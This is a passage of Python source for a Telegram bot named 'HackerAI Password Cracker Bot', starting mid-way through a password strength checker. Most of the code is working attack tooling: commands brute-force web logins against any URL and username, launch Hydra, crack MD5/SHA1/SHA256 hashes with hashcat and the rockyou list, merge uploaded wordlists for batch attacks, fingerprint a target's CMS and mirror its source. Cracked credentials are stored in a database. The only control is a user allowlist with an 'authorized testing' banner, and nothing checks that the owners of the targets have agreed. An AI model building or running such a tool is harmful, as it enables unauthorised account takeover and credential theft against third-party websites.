        color = "🟡"
    elif score <= 8:
        rating = "✅ STRONG"
        color = "🟢"
    else:
        rating = "🏆 VERY STRONG"
        color = "🟢"
    
    # Time to crack estimate
    if entropy < 28:
        crack_time = "Instant (seconds)"
    elif entropy < 36:
        crack_time = "Minutes"
    elif entropy < 60:
        crack_time = "Hours to days"
    elif entropy < 80:
        crack_time = "Months to years"
    else:
        crack_time = "Centuries"
    
    result = (
        f"🔐 *Password Strength Analysis*\n\n"
        f"Password: `{'*' * length}`\n"
        f"Rating: {color} *{rating}*\n\n"
        f"📊 *Details:*\n"
        + "\n".join(feedback) +
        f"\n\n⏱️ *Estimated crack time:* {crack_time}\n\n"
        f"*Recommendations:*\n"
    )
    
    recs = []
    if length < 12:
        recs.append("• Use at least 12 characters")
    if not has_upper:
        recs.append("• Add uppercase letters")
    if not has_lower:
        recs.append("• Add lowercase letters")
    if not has_digit:
        recs.append("• Add numbers")
    if not has_special:
        recs.append("• Add special characters (!@#$% etc)")
    if "common" in result:
        recs.append("• Avoid common passwords")
    if "sequence" in result:
        recs.append("• Avoid sequential characters")
    
    result += "\n".join(recs) if recs else "✅ Password looks good!"
    
    return result

# ========================
# TELEGRAM HANDLERS
# ========================

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Main menu."""
    user_id = update.effective_user.id
    if not check_auth(user_id):
        await update.message.reply_text("❌ Unauthorized. You are not in the authorized users list.")
        return
    
    total_cracked, total_targets, total_wordlists, total_downloads = get_stats()
    
    keyboard = [
        [InlineKeyboardButton("🌐 Brute Force Login Page", callback_data='web_brute')],
        [InlineKeyboardButton("🔑 Hash Cracker (MD5/SHA1/SHA256)", callback_data='hash_crack')],
        [InlineKeyboardButton("⚡ Hydra Attack (Advanced)", callback_data='hydra')],
        [InlineKeyboardButton("📋 John the Ripper", callback_data='john')],
        [InlineKeyboardButton("🕵️ CMS Detection", callback_data='cms_detect')],
        [InlineKeyboardButton("🔐 Password Strength Analyzer", callback_data='pwd_strength')],
        [InlineKeyboardButton("📥 Download Website Source Code", callback_data='download_site')],
        [InlineKeyboardButton("📂 Batch Password Cracking (TXT Files)", callback_data='batch_crack')],
        [InlineKeyboardButton("📊 Statistics", callback_data='stats')],
    ]
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        "🔓 *HackerAI Password Cracker Bot v3.0*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "⚠️ *Authorized Penetration Testing Only*\n\n"
        f"📊 Stats: {total_cracked} passwords cracked | {total_targets} targets\n"
        f"📂 {total_wordlists} wordlists uploaded | 🌐 {total_downloads} sites downloaded\n\n"
        "📝 *Commands:*\n"
        "/brute `<url>` `<user>` - Web login brute force\n"
        "/hash `<hash>` - Crack a hash\n"
        "/hydra `<url>` `<user>` - Hydra attack\n"
        "/cms `<url>` - Detect CMS\n"
        "/check `<password>` - Analyze strength\n"
        "/download `<url>` - Download site source\n"
        "/batch `<url>` `<user>` - Batch crack with uploaded wordlists\n"
        "/wordlists - Manage uploaded wordlists\n"
        "/rockyou - RockYou info\n"
        "/help - All commands",
        parse_mode='Markdown',
        reply_markup=reply_markup
    )

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle button presses."""
    query = update.callback_query
    await query.answer()
    
    user_id = update.effective_user.id
    if not check_auth(user_id):
        await query.edit_message_text("❌ Unauthorized.")
        return
    
    data = query.data
    
    if data == 'web_brute':
        await query.edit_message_text(
            "🌐 *Web Login Brute Force*\n\n"
            "Usage: `/brute <url> <username>`\n\n"
            "Example: `/brute https://example.com/login admin`\n\n"
            "The bot will test the 100 most common passwords.\n\n"
            "Or send URL to auto-detect forms first.",
            parse_mode='Markdown'
        )
        context.user_data['mode'] = 'web_brute'
    
    elif data == 'hash_crack':
        await query.edit_message_text(
            "🔑 *Hash Cracker*\n\n"
            "Supported: MD5(32), SHA1(40), SHA256(64), NTLM\n\n"
            "Usage: `/hash <hash_value>`\n\n"
            "Or: `crack <hash_value>`\n\n"
            "Uses rockyou + best64 rules.",
            parse_mode='Markdown'
        )
        context.user_data['mode'] = 'hash_crack'
    
    elif data == 'hydra':
        await query.edit_message_text(
            "⚡ *Hydra Attack*\n\n"
            "Usage: `/hydra <url> <username>`\n\n"
            "Example: `/hydra https://target.com/login admin`\n\n"
            "Auto form detection • 4 threads • Session saving",
            parse_mode='Markdown'
        )
        context.user_data['mode'] = 'hydra'
    
    elif data == 'john':
        await query.edit_message_text(
            "📋 *John the Ripper*\n\n"
            "Send a hash or hash file to crack.\n\n"
            "Usage: `/john <hash>`",
            parse_mode='Markdown'
        )
        context.user_data['mode'] = 'john'
    
    elif data == 'cms_detect':
        await query.edit_message_text(
            "🕵️ *CMS/Technology Detection*\n\n"
            "Usage: `/cms <url>`\n\n"
            "Detects: WordPress, Joomla, Drupal, Laravel, Django, etc.",
            parse_mode='Markdown'
        )
        context.user_data['mode'] = 'cms_detect'
    
    elif data == 'pwd_strength':
        await query.edit_message_text(
            "🔐 *Password Strength Analyzer*\n\n"
            "Send a password to analyze:\n"
            "• Length • Diversity • Entropy • Crack time estimate\n\n"
            "Usage: `/check <password>` or just send the password",
            parse_mode='Markdown'
        )
        context.user_data['mode'] = 'pwd_strength'
    
    elif data == 'download_site':
        await query.edit_message_text(
            "📥 *Website Source Code Downloader*\n\n"
            "Downloads complete website source: HTML, JS, CSS, assets\n\n"
            "Usage: `/download <url>`\n\n"
            "Example: `/download https://example.com`\n\n"
            "Or just send the URL!\n\n"
            "Returns a ZIP file with all source code.",
            parse_mode='Markdown'
        )
        context.user_data['mode'] = 'download_site'
    
    elif data == 'batch_crack':
        await query.edit_message_text(
            "📂 *Batch Password Cracking (Multi-TXT)*\n\n"
            "Upload unlimited `.txt` password files, then crack!\n\n"
            "*Steps:*\n"
            "1️⃣ Upload `.txt` files with passwords (one per line)\n"
            "2️⃣ Use `/batch <url> <username>` to crack with ALL uploaded lists\n"
            "3️⃣ Or use `/batch_hash <hash>` to crack hashes\n\n"
            "*Manage:* `/wordlists` to see/delete uploaded files\n\n"
            "Send `.txt` files now or use the command above!",
            parse_mode='Markdown'
        )
        context.user_data['mode'] = 'batch_crack'
    
    elif data == 'stats':
        total, targets, wordlists, downloads = get_stats()
        await query.edit_message_text(
            f"📊 *Statistics*\n\n"
            f"Passwords cracked: `{total}`\n"
            f"Targets: `{targets}`\n"
            f"Uploaded wordlists: `{wordlists}`\n"
            f"Downloaded websites: `{downloads}`\n\n"
            f"Bot active and ready!",
            parse_mode='Markdown'
        )

async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle text messages."""
    user_id = update.effective_user.id
    if not check_auth(user_id):
        await update.message.reply_text("❌ Unauthorized.")
        return
    
    text = update.message.text.strip()
    mode = context.user_data.get('mode', None)
    
    # --- DOWNLOAD SITE MODE ---
    if mode == 'download_site' and text.startswith(('http://', 'https://')):
        await update.message.reply_text(f"📥 Downloading website source code from `{text}`...\n\n⏳ This may take a while for larger sites.", parse_mode='Markdown')
        
        result = await download_website(text)
        
        if result['success'] and result['file_count'] > 0 and result['zip_path']:
            # Save to DB
            file_size = os.path.getsize(result['zip_path'])
            save_download_record(user_id, text, result['zip_path'], result['file_count'], file_size)
            
            # Send ZIP file
            with open(result['zip_path'], 'rb') as f:
                await update.message.reply_document(
                    document=f,
                    filename=os.path.basename(result['zip_path']),
                    caption=(
                        f"✅ *Website Downloaded!*\n\n"
                        f"URL: `{text}`\n"
                        f"Files: `{result['file_count']}`\n"
                        f"Pages scanned: `{result['pages_visited']}`\n"
                        f"Size: `{file_size / 1024:.1f} KB`\n"
                        f"Time: `{result['elapsed_seconds']:.1f}s`\n\n"
                        f"Contains: HTML, JS, CSS, images, fonts, configs"
                    ),
                    parse_mode='Markdown'
                )
        else:
            await update.message.reply_text(
                f"❌ Failed to download `{text}`\n\n"
                f"Possible reasons:\n"
                f"• Site blocks bots\n"
                f"• Site is too large\n"
                f"• Network error\n"
                f"• No accessible resources",
                parse_mode='Markdown'
            )
        
        context.user_data['mode'] = None
        return
    
    # --- BATCH CRACK MODE ---
    elif mode == 'batch_crack':
        # Get user's wordlists
        wordlists = get_wordlists_for_user(user_id)
        if not wordlists:
            await update.message.reply_text(
                "📂 No wordlists uploaded yet. Send `.txt` files with passwords first!\n\n"
                "Format: one password per line.",
                parse_mode='Markdown'
            )
        else:
            wl_list = "\n".join([f"  `{wl[0]}`. {wl[1]} ({wl[2]} passwords)" for wl in wordlists])
            await update.message.reply_text(
                f"📂 *Your Uploaded Wordlists:*\n\n"
                f"{wl_list}\n\n"
                f"Use `/batch <url> <username>` to start cracking!\n"
                f"Use `/wordlists` to manage.",
                parse_mode='Markdown'
            )
        context.user_data['mode'] = None
        return
    
    # Generic mode detection for URLs
    if text.startswith(('http://', 'https://')):
        # Check if it looks like a direct login
        await update.message.reply_text(
            f"🔍 *Detected URL:* `{text}`\n\n"
            f"Options:\n"
            f"• `/brute {text} <username>` - Brute force login\n"
            f"• `/hydra {text} <username>` - Hydra attack\n"
            f"• `/cms {text}` - Detect CMS\n"
            f"• `/download {text}` - Download source code",
            parse_mode='Markdown'
        )
        return

async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle uploaded documents (TXT wordlist files)."""
    user_id = update.effective_user.id
    if not check_auth(user_id):
        await update.message.reply_text("❌ Unauthorized.")
        return
    
    document = update.message.document
    
    # Only accept text files
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ Only `.txt` files are accepted. Please send a text file with passwords (one per line).")
        return
    
    # Download the file
    file = await context.bot.get_file(document.file_id)
    
    # Save to uploads directory
    uploads_dir = os.path.join(RESULTS_DIR, "uploads", str(user_id))
    os.makedirs(uploads_dir, exist_ok=True)
    
    safe_filename = f"{int(time.time())}_{document.file_name}"
    file_path = os.path.join(uploads_dir, safe_filename)
    
    await file.download_to_drive(file_path)
    
    # Count passwords
    passwords = read_passwords_from_file(file_path)
    count = len(passwords)
    
    if count == 0:
        os.remove(file_path)
        await update.message.reply_text("❌ Empty file! No passwords found. Each line should contain one password.")
        return
    
    # Save to database
    wl_id = save_wordlist_record(user_id, document.file_name, file_path, count)
    
    await update.message.reply_text(
        f"✅ *Wordlist Uploaded!*\n\n"
        f"Filename: `{document.file_name}`\n"
        f"Passwords: `{count}`\n"
        f"ID: `{wl_id}`\n\n"
        f"Use `/batch <url> <username>` to crack with this wordlist!\n"
        f"Upload more `.txt` files to build your collection.",
        parse_mode='Markdown'
    )

async def download_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /download command."""
    if not check_auth(update.effective_user.id):
        await update.message.reply_text("❌ Unauthorized.")
        return
    
    if not context.args:
        await update.message.reply_text(
            "Usage: `/download <url>`\n\n"
            "Example: `/download https://example.com`\n\n"
            "Downloads complete website source code (HTML, JS, CSS, assets) as ZIP.",
            parse_mode='Markdown'
        )
        return
    
    url = sanitize_url(context.args[0])
    
    msg = await update.message.reply_text(
        f"📥 *Downloading website source code...*\n\n"
        f"URL: `{url}`\n"
        f"⏳ This may take time for larger sites...",
        parse_mode='Markdown'
    )
    
    result = await download_website(url)
    
    if result['success'] and result['file_count'] > 0 and result['zip_path']:
        file_size = os.path.getsize(result['zip_path'])
        save_download_record(update.effective_user.id, url, result['zip_path'], result['file_count'], file_size)
        
        with open(result['zip_path'], 'rb') as f:
            await update.message.reply_document(
                document=f,
                filename=os.path.basename(result['zip_path']),
                caption=(
                    f"✅ *Website Downloaded!*\n\n"
                    f"URL: `{url}`\n"
                    f"Files: `{result['file_count']}`\n"
                    f"Pages: `{result['pages_visited']}`\n"
                    f"Size: `{file_size / 1024:.1f} KB`\n"
                    f"Time: `{result['elapsed_seconds']:.1f}s`"
                ),
                parse_mode='Markdown'
            )
        
        await msg.delete()
    else:
        await msg.edit_text(
            f"❌ *Download Failed*\n\n"
            f"Could not download `{url}`.\n"
            f"Check URL or try again later.",
            parse_mode='Markdown'
        )

async def batch_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /batch command - crack with uploaded wordlists."""
    user_id = update.effective_user.id
    if not check_auth(user_id):
        await update.message.reply_text("❌ Unauthorized.")
        return
    
    if len(context.args) < 2:
        await update.message.reply_text(
            "Usage: `/batch <url> <username>`\n\n"
            "Example: `/batch https://target.com/login admin`\n\n"
            "Uses ALL your uploaded wordlists combined!\n"
            "Upload `.txt` files first, then use this command.",
            parse_mode='Markdown'
        )
        return
    
    url = sanitize_url(context.args[0])
    username = context.args[1]
    
    # Get all wordlists for this user
    wordlists = get_wordlists_for_user(user_id)
    
    if not wordlists:
        await update.message.reply_text(
            "❌ No wordlists uploaded!\n\n"
            "Please upload `.txt` password files first (one password per line).\n"
            "Send them as documents in this chat.",
            parse_mode='Markdown'
        )
        return
    
    total_passwords = sum(wl[2] for wl in wordlists)
    
    if total_passwords == 0:
        await update.message.reply_text("❌ All wordlists are empty!")
        return
    
    msg = await update.message.reply_text(
        f"📂 *Batch Password Cracking Started*\n\n"
        f"Target: `{url}`\n"
        f"Username: `{username}`\n"
        f"Wordlists: `{len(wordlists)}`\n"
        f"Total passwords: `{total_passwords}`\n\n"
        f"⏳ Processing... This may take a while.",
        parse_mode='Markdown'
    )
    
    # Read all passwords from all wordlists
    all_passwords = []
    for wl in wordlists:
        wl_passwords = read_passwords_from_file(wl[2])  # wl[2] is file_path
        all_passwords.extend(wl_passwords)
    
    # Deduplicate
    all_passwords = list(dict.fromkeys(all_passwords))
    
    await msg.edit_text(
        f"📂 *Batch Password Cracking*\n\n"
        f"Target: `{url}`\n"
        f"Username: `{username}`\n"
        f"Unique passwords: `{len(all_passwords)}`\n\n"
        f"⚡ Launching brute force attack...",
        parse_mode='Markdown'
    )
    
    # Run the attack
    result = await batch_web_bruteforce(url, username, all_passwords)
    
    if result['success']:
        save_cracked(url, username, result['password'], 'batch_brute')
        await msg.edit_text(
            f"🎯 *PASSWORD FOUND!*\n\n"
            f"Target: `{url}`\n"
            f"Username: `{username}`\n"
            f"Password: `{result['password']}`\n"
            f"Attempts: `{result['attempts']}`\n\n"
            f"✅ Credential saved to database!",
            parse_mode='Markdown'
        )
    else:
        await msg.edit_text(
            f"❌ *Batch Cracking Complete*\n\n"
            f"Target: `{url}`\n"
            f"Attempts: `{result['attempts']}`\n"
            f"Status: No valid password found\n\n"
            f"Try adding more wordlists or using `/hydra`.",
            parse_mode='Markdown'
        )

async def batch_hash_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /batch_hash command - crack hash with uploaded wordlists."""
    user_id = update.effective_user.id
    if not check_auth(user_id):
        await update.message.reply_text("❌ Unauthorized.")
        return
    
    if not context.args:
        await update.message.reply_text(
            "Usage: `/batch_hash <hash>`\n\n"
            "Cracks hash using ALL your uploaded wordlists.",
            parse_mode='Markdown'
        )
        return
    
    hash_value = context.args[0].strip().lower()
    
    # Detect hash type
    if len(hash_value) == 32:
        htype = 'md5'
    elif len(hash_value) == 40:
        htype = 'sha1'
    elif len(hash_value) == 64:
        htype = 'sha256'
    else:
        await update.message.reply_text("❌ Unknown hash type. Supported: MD5(32), SHA1(40), SHA256(64)")
        return
    
    # Get wordlists
    wordlists = get_wordlists_for_user(user_id)
    if not wordlists:
        await update.message.reply_text("❌ No wordlists uploaded. Upload `.txt` files first.")
        return
    
    all_passwords = []
    for wl in wordlists:
        all_passwords.extend(read_passwords_from_file(wl[2]))
    all_passwords = list(dict.fromkeys(all_passwords))
    
    if not all_passwords:
        await update.message.reply_text("❌ Wordlists are empty!")
        return
    
    msg = await update.message.reply_text(
        f"🔑 *Batch Hash Cracking*\n\n"
        f"Hash: `{hash_value}`\n"
        f"Type: `{htype}`\n"
        f"Passwords: `{len(all_passwords)}`\n\n"
        f"⏳ Cracking...",
        parse_mode='Markdown'
    )
    
    result = await batch_hashcat_attack(hash_value, htype, all_passwords)
    
    if result['success']:
        save_cracked(f"hash:{htype}", "N/A", result['password'], 'batch_hashcat')
        await msg.edit_text(
            f"✅ *CRACKED!*\n\n"
            f"Hash: `{hash_value}`\n"
            f"Type: `{htype}`\n"
            f"Password: `{result['password']}`\n\n"
            f"Method: Batch hashcat with {len(all_passwords)} passwords",
            parse_mode='Markdown'
        )
    else:
        await msg.edit_text(
            f"❌ *Failed*\n\n"
            f"Hash: `{hash_value}`\n"
            f"Type: `{htype}`\n\n"
            f"Password not found in {len(all_passwords)} passwords.\n"
            f"Upload larger wordlists and try again.",
            parse_mode='Markdown'
        )

async def wordlists_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Manage uploaded wordlists."""
    user_id = update.effective_user.id
    if not check_auth(user_id):
        await update.message.reply_text("❌ Unauthorized.")
        return
    
    wordlists = get_wordlists_for_user(user_id)
    
    if not wordlists:
        await update.message.reply_text(
            "📂 *Your Wordlists*\n\n"
            "No wordlists uploaded yet.\n\n"
            "Send `.txt` files with passwords (one per line) to add them!",
            parse_mode='Markdown'
        )
        return
    
    keyboard = []
    for wl in wordlists:
        wl_id, filename, count, uploaded_at = wl
        keyboard.append([
            InlineKeyboardButton(
                f"🗑️ {filename} ({count} pwds)",
                callback_data=f'del_wl_{wl_id}'
            )
        ])
    
    keyboard.append([InlineKeyboardButton("🔙 Back", callback_data='back_menu')])
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        f"📂 *Your Wordlists ({len(wordlists)} files)*\n\n"
        f"Total unique passwords will be merged when cracking.\n\n"
        f"Tap to delete or use `/batch` to crack.",
        parse_mode='Markdown',
        reply_markup=reply_markup
    )

async def delete_wordlist_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle wordlist deletion."""
    query = update.callback_query
    await query.answer()
    
    data = query.data
    if data.startswith('del_wl_'):
        wl_id = int(data.replace('del_wl_', ''))
        delete_wordlist(wl_id)
        await query.edit_message_text("✅ Wordlist deleted!")
    elif data == 'back_menu':
        await query.edit_message_text("🔙 Returning to menu...")

async def brute_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /brute command."""
    if not check_auth(update.effective_user.id):
        await update.message.reply_text("❌ Unauthorized.")
        return
    
    args = context.args
    if len(args) < 2:
        await update.message.reply_text(
            "Usage: `/brute <url> <username>`\n\n"
            "Example: `/brute https://example.com/login admin`",
            parse_mode='Markdown'
        )
        return
    
    url = sanitize_url(args[0])
    username = args[1]
    
    msg = await update.message.reply_text(
        f"🔍 *Starting brute force attack...*\n\n"
        f"Target: `{url}`\n"
        f"Username: `{username}`\n"
        f"Passwords: {len(EXTENDED_PASSWORD_LIST)}\n"
        f"Status: ⏳ Testing...",
        parse_mode='Markdown'
    )
    
    result = await web_login_bruteforce(url, username, EXTENDED_PASSWORD_LIST)
    
    if result['success']:
        save_cracked(url, username, result['password'], 'web_brute')
        await msg.edit_text(
            f"🎯 *PASSWORD FOUND!*\n\n"
            f"Target: `{url}`\n"
            f"Username: `{username}`\n"
            f"Password: `{result['password']}`\n"
            f"Attempts: {result['attempts']}\n\n"
            f"✅ Credential saved to database.",
            parse_mode='Markdown'
        )
    else:
        await msg.edit_text(
            f"❌ *Brute force completed*\n\n"
            f"Target: `{url}`\n"
            f"Attempts: {result['attempts']}\n"
            f"No valid password found in common list.\n\n"
            f"Try `/hydra` or `/batch` for larger wordlist.",
            parse_mode='Markdown'
        )

async def hash_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /hash command."""
    if not check_auth(update.effective_user.id):
        await update.message.reply_text("❌ Unauthorized.")
        return
    
    if not context.args:
        await update.message.reply_text(
            "Usage: `/hash <hash_value>`\n\n"
            "Supports: MD5 (32), SHA1 (40), SHA256 (64)",
            parse_mode='Markdown'
        )
        return
    
    hash_value = context.args[0].strip().lower()
    
    if len(hash_value) == 32:
        htype = 'md5'
    elif len(hash_value) == 40:
        htype = 'sha1'
    elif len(hash_value) == 64:
        htype = 'sha256'
    else:
        await update.message.reply_text("❌ Unknown hash type. Supported: MD5(32), SHA1(40), SHA256(64)")
        return
    
    msg = await update.message.reply_text(
        f"🔑 *Cracking...*\n\n"
        f"Hash: `{hash_value}`\n"
        f"Type: `{htype}`",
        parse_mode='Markdown'
    )
    
    result = await hashcat_attack(hash_value, htype)
    
    if result['success']:
        save_cracked(f"hash:{htype}", "N/A", result['password'], 'hashcat')
        await msg.edit_text(
            f"✅ *CRACKED!*\n\n"
            f"Hash: `{hash_value}`\n"
            f"Type: `{htype}`\n"
            f"Password: `{result['password']}`\n\n"
            f"Method: Hashcat + rockyou + best64 rules",
            parse_mode='Markdown'
        )
    else:
        await msg.edit_text(
            f"❌ *Failed*\n\n"
            f"Hash: `{hash_value}`\n"
            f"Type: `{htype}`\n\n"
            f"Password not found in rockyou.\n"
            f"Try `/batch_hash {hash_value}` with your own wordlists.",
            parse_mode='Markdown'
        )

async def hydra_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /hydra command."""
    if not check_auth(update.effective_user.id):
        await update.message.reply_text("❌ Unauthorized.")
        return
    
    if len(context.args) < 2:
        await update.message.reply_text(
            "Usage: `/hydra <url> <username>`\n\n"
            "Example: `/hydra https://target.com/login admin`",
            parse_mode='Markdown'
        )
        return
    
    url = sanitize_url(context.args[0])
    username = context.args[1]
    
    msg = await update.message.reply_text(
        f"⚡ *Starting Hydra attack...*\n\n"
        f"Target: `{url}`\n"
        f"Username: `{username}`\n\n"
        f"⏳ This may take 5-10 minutes with rockyou...",
        parse_mode='Markdown'
    )
    
    result = await hydra_attack(url, username)
    
    if result['success']:
        save_cracked(url, username, result['password'], 'hydra')
        await msg.edit_text(
            f"🎯 *HYDRA FOUND PASSWORD!*\n\n"
            f"Target: `{url}`\n"
            f"Username: `{username}`\n"
            f"Password: `{result['password']}`\n\n"
            f"📝 Output:\n`{result['output'][:500]}`",
            parse_mode='Markdown'
        )
    else:
        await msg.edit_text(
            f"❌ *Hydra completed - no password found*\n\n"
            f"Output:\n`{result['output'][:500]}`",
            parse_mode='Markdown'
        )

async def cms_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """CMS detection."""
    if not check_auth(update.effective_user.id):
        return
    
    if not context.args:
        await update.message.reply_text("Usage: `/cms <url>`")
        return
    
    url = sanitize_url(context.args[0])
    msg = await update.message.reply_text(f"🕵️ Detecting CMS for {url}...")
    cms = detect_cms(url)
    
    if cms:
        await msg.edit_text(
            f"✅ *CMS/Tech Stack:*\n\n"
            f"Target: `{url}`\n"
            f"Detected: `{cms}`\n\n"
            f"Now try: `/brute {url} admin` or `/download {url}`",
            parse_mode='Markdown'
        )
    else:
        await msg.edit_text("❌ Could not detect CMS.")

async def check_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Password strength checker."""
    if not check_auth(update.effective_user.id):
        return
    
    if not context.args:
        await update.message.reply_text("Usage: `/check <password>`")
        return
    
    password = ' '.join(context.args)
    result = check_password_strength_advanced(password)
    await update.message.reply_text(result, parse_mode='Markdown')

async def rockyou_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Download rockyou wordlist info."""
    if not check_auth(update.effective_user.id):
        return
    
    await update.message.reply_text(
        "📥 *RockYou Wordlist*\n\n"
        "```bash\n"
        "# Kali (pre-installed):\n"
        "gunzip /usr/share/wordlists/rockyou.txt.gz\n\n"
        "# Download:\n"
        "wget https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt\n"
        "```\n\n"
        "Or upload your own `.txt` files and use `/batch`!",
        parse_mode='Markdown'
    )

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Help menu."""
    if not check_auth(update.effective_user.id):
        return
    
    help_text = """
*📖 HackerAI Password Cracker Bot v3.0 - Help*

*🔹 Commands:*
`/start` - Main menu
`/help` - Show this help

*🌐 Web Attacks:*
`/brute <url> <user>` - Web login brute force (100 common pwds)
`/hydra <url> <user>` - Hydra multi-threaded attack
`/cms <url>` - Detect CMS/technology

*📥 Website Downloader (NEW):*
`/download <url>` - Download full site source code (HTML, JS, CSS)

*📂 Batch Cracking with TXT Files (NEW):*
Send `.txt` file - Upload unlimited password lists
`/batch <url> <user>` - Crack with ALL uploaded wordlists
`/batch_hash <hash>` - Crack hash with uploaded lists
`/wordlists` - Manage your wordlist files

*🔑 Hash Cracking:*
`/hash <hash>` - Crack MD5/SHA1/SHA256
`/john <hash>` - Crack with John the Ripper

*🔐 Utilities:*
`/check <password>` - Password strength analysis
`/rockyou` - RockYou wordlist info
`/stats` - View statistics

*💡 Example Flow:*
1. Upload password.txt files
2. `/batch https://target.com/login admin`
3. Or: `/download https://target.com`
"""
    await update.message.reply_text(help_text, parse_mode='Markdown')

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Show statistics."""
    if not check_auth(update.effective_user.id):
        return
    
    total, targets, wordlists, downloads = get_stats()
    await update.message.reply_text(
        f"📊 *Statistics*\n\n"
        f"Passwords cracked: `{total}`\n"
        f"Targets: `{targets}`\n"
        f"Uploaded wordlists: `{wordlists}`\n"
        f"Downloaded websites: `{downloads}`\n\n"
        f"Bot v3.0 - Ready for action!",
        parse_mode='Markdown'
    )

# ========================
# MAIN (SINGLE INSTANCE - FIXED)
# ========================

def main():
    """Start the bot."""
    # Initialize database
    init_db()
    
    # Create application
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Register handlers
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("brute", brute_command))
    application.add_handler(CommandHandler("hash", hash_command))
    application.add_handler(CommandHandler("hydra", hydra_command))
    application.add_handler(CommandHandler("cms", cms_command))
    application.add_handler(CommandHandler("check", check_command))
    application.add_handler(CommandHandler("download", download_command))
    application.add_handler(CommandHandler("batch", batch_command))
    application.add_handler(CommandHandler("batch_hash", batch_hash_command))
    application.add_handler(CommandHandler("wordlists", wordlists_command))
    application.add_handler(CommandHandler("rockyou", rockyou_command))
    application.add_handler(CommandHandler("stats", stats_command))
    
    # Callback handlers
    application.add_handler(CallbackQueryHandler(button_callback, pattern='^(?!del_wl_|back_menu).*$'))
    application.add_handler(CallbackQueryHandler(delete_wordlist_callback, pattern='^(del_wl_|back_menu).*$'))
    
    # Message handlers
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    
    # Start
    logger.info("🤖 HackerAI Password Cracker Bot v3.0 started!")
    print("🤖 Bot is running... Press Ctrl+C to stop.")
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()